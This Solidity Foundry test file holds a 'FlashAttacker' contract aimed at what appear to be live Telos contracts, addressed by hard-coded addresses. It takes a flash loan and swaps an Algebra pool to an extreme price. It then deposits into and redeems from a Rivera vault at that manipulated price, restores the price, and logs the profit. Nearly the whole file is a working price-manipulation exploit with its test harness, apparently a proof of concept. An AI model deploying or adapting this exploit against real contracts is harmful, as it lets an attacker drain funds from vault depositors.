// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
import "./RiveraSpot.t.sol";
interface IUniPoolF {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
    function token0() external view returns(address);
    function fee() external view returns(uint24);
}
contract FlashAttacker {
    IERC20X constant WTLOS=IERC20X(0xD102cE6A4dB07D247fcc28F366A623Df0938CA9E);
    IERC20X constant STLOS=IERC20X(0xB4B01216a5Bc8F1C8A33CD990A1239030E60C905);
    IERC20X constant VAULT=IERC20X(0x67e07BFfce318ADbA7b08618CBf4B8E271499197);
    ITelosEscrowX constant ESCROW=ITelosEscrowX(0x95F5713A1422Aa3FBD3DCB8D553945C128ee3855);
    IAlgebraPoolX constant POOL=IAlgebraPoolX(0xF9a8400FA03316aF5f49654D43676f8A29B164DC);
    IUniPoolF constant OKU=IUniPoolF(0xA89C1C7d0975f1A98442E96e18a292982B12b3CD);
    uint160 constant RESTORE=uint160(88550787793668023840983285416);
    uint160 constant L30K=uint160(17679518415848024700000000000);
    uint256 public flashFee;
    uint256 public loanAmt;
    uint256 public liquidAfterRedeem;
    bool public done;
    receive() external payable {}
    function start(uint256 loan) external {
        loanAmt=loan;
        OKU.flash(address(this),loan,0,abi.encode(loan));
    }
    function uniswapV3FlashCallback(uint256 fee0,uint256,bytes calldata data) external {
        require(msg.sender==address(OKU),"not oku");
        flashFee=fee0;
        uint256 loan=abi.decode(data,(uint256));
        // mint STLOS with 40k WTLOS from combined 50k
        WTLOS.approve(address(STLOS),40000e18);
        IERC4626X(address(STLOS)).deposit(40000e18,address(this));
        POOL.swap(address(this),true,int256(uint256(type(uint128).max)),uint160(17679518415848078729890725251),hex"01");
        WTLOS.approve(address(VAULT),10000e18);
        IVaultX(address(VAULT)).deposit(10000e18,address(this));
        POOL.swap(address(this),false,int256(uint256(type(uint128).max)),RESTORE,hex"01");
        IVaultX(address(VAULT)).redeem(IVaultX(address(VAULT)).balanceOf(address(this)),address(this),address(this));
        liquidAfterRedeem=WTLOS.balanceOf(address(this));
        uint256 repay=loan+fee0;
        require(liquidAfterRedeem>=repay,"cannot repay flashloan atomically");
        WTLOS.transfer(address(OKU),repay);
        done=true;
    }
    function redeemStlos() external {
        uint256 sh=STLOS.balanceOf(address(this));
        if(sh>0) IERC4626X(address(STLOS)).redeem(sh,address(this),address(this));
    }
    function withdrawEscrow() external { ITelosEscrowWithdraw(address(0x95F5713A1422Aa3FBD3DCB8D553945C128ee3855)).withdraw(); }
    function wrapAll() external { IWETHX(address(WTLOS)).deposit{value:address(this).balance}(); }
    function sweep(address to) external { WTLOS.transfer(to,WTLOS.balanceOf(address(this))); }
    function algebraSwapCallback(int256 a0,int256 a1,bytes calldata) external {
        require(msg.sender==address(POOL),"not pool");
        if(a0>0) STLOS.transfer(msg.sender,uint256(a0));
        if(a1>0) WTLOS.transfer(msg.sender,uint256(a1));
    }
}
contract FlashTest is Test {
    IERC20X constant WTLOS=IERC20X(0xD102cE6A4dB07D247fcc28F366A623Df0938CA9E);
    ITelosEscrowX constant ESCROW=ITelosEscrowX(0x95F5713A1422Aa3FBD3DCB8D553945C128ee3855);
    IUniPoolF constant OKU=IUniPoolF(0xA89C1C7d0975f1A98442E96e18a292982B12b3CD);
    function test_partial_flashloan() public {
        console2.log("oku fee",OKU.fee());
        console2.log("oku WTLOS bal",WTLOS.balanceOf(address(OKU)));
        uint256 loan=20000e18;
        FlashAttacker atk=new FlashAttacker();
        // own capital 30000 WTLOS funded by deal/wrap
        vm.deal(address(this),30000e18);
        IWETHX(address(WTLOS)).deposit{value:30000e18}();
        WTLOS.transfer(address(atk),30000e18);
        atk.start(loan);
        console2.log("flashFee",atk.flashFee());
        console2.log("liquidAfterRedeem",atk.liquidAfterRedeem());
        console2.log("done",atk.done());
        atk.redeemStlos();
        uint256 esc=ESCROW.balanceOf(address(atk));
        vm.warp(block.timestamp+ESCROW.lockDuration()+1);
        atk.withdrawEscrow(); atk.wrapAll();
        uint256 finalW=WTLOS.balanceOf(address(atk));
        atk.sweep(address(this));
        uint256 ownFinal=WTLOS.balanceOf(address(this));
        console2.log("escrow",esc);
        console2.log("ownFinal",ownFinal);
        console2.log("profit vs 30k",ownFinal-30000e18);
        console2.log("profit if own50k-noflash 10155 vs",ownFinal+loan+atk.flashFee()-50000e18);
    }
}
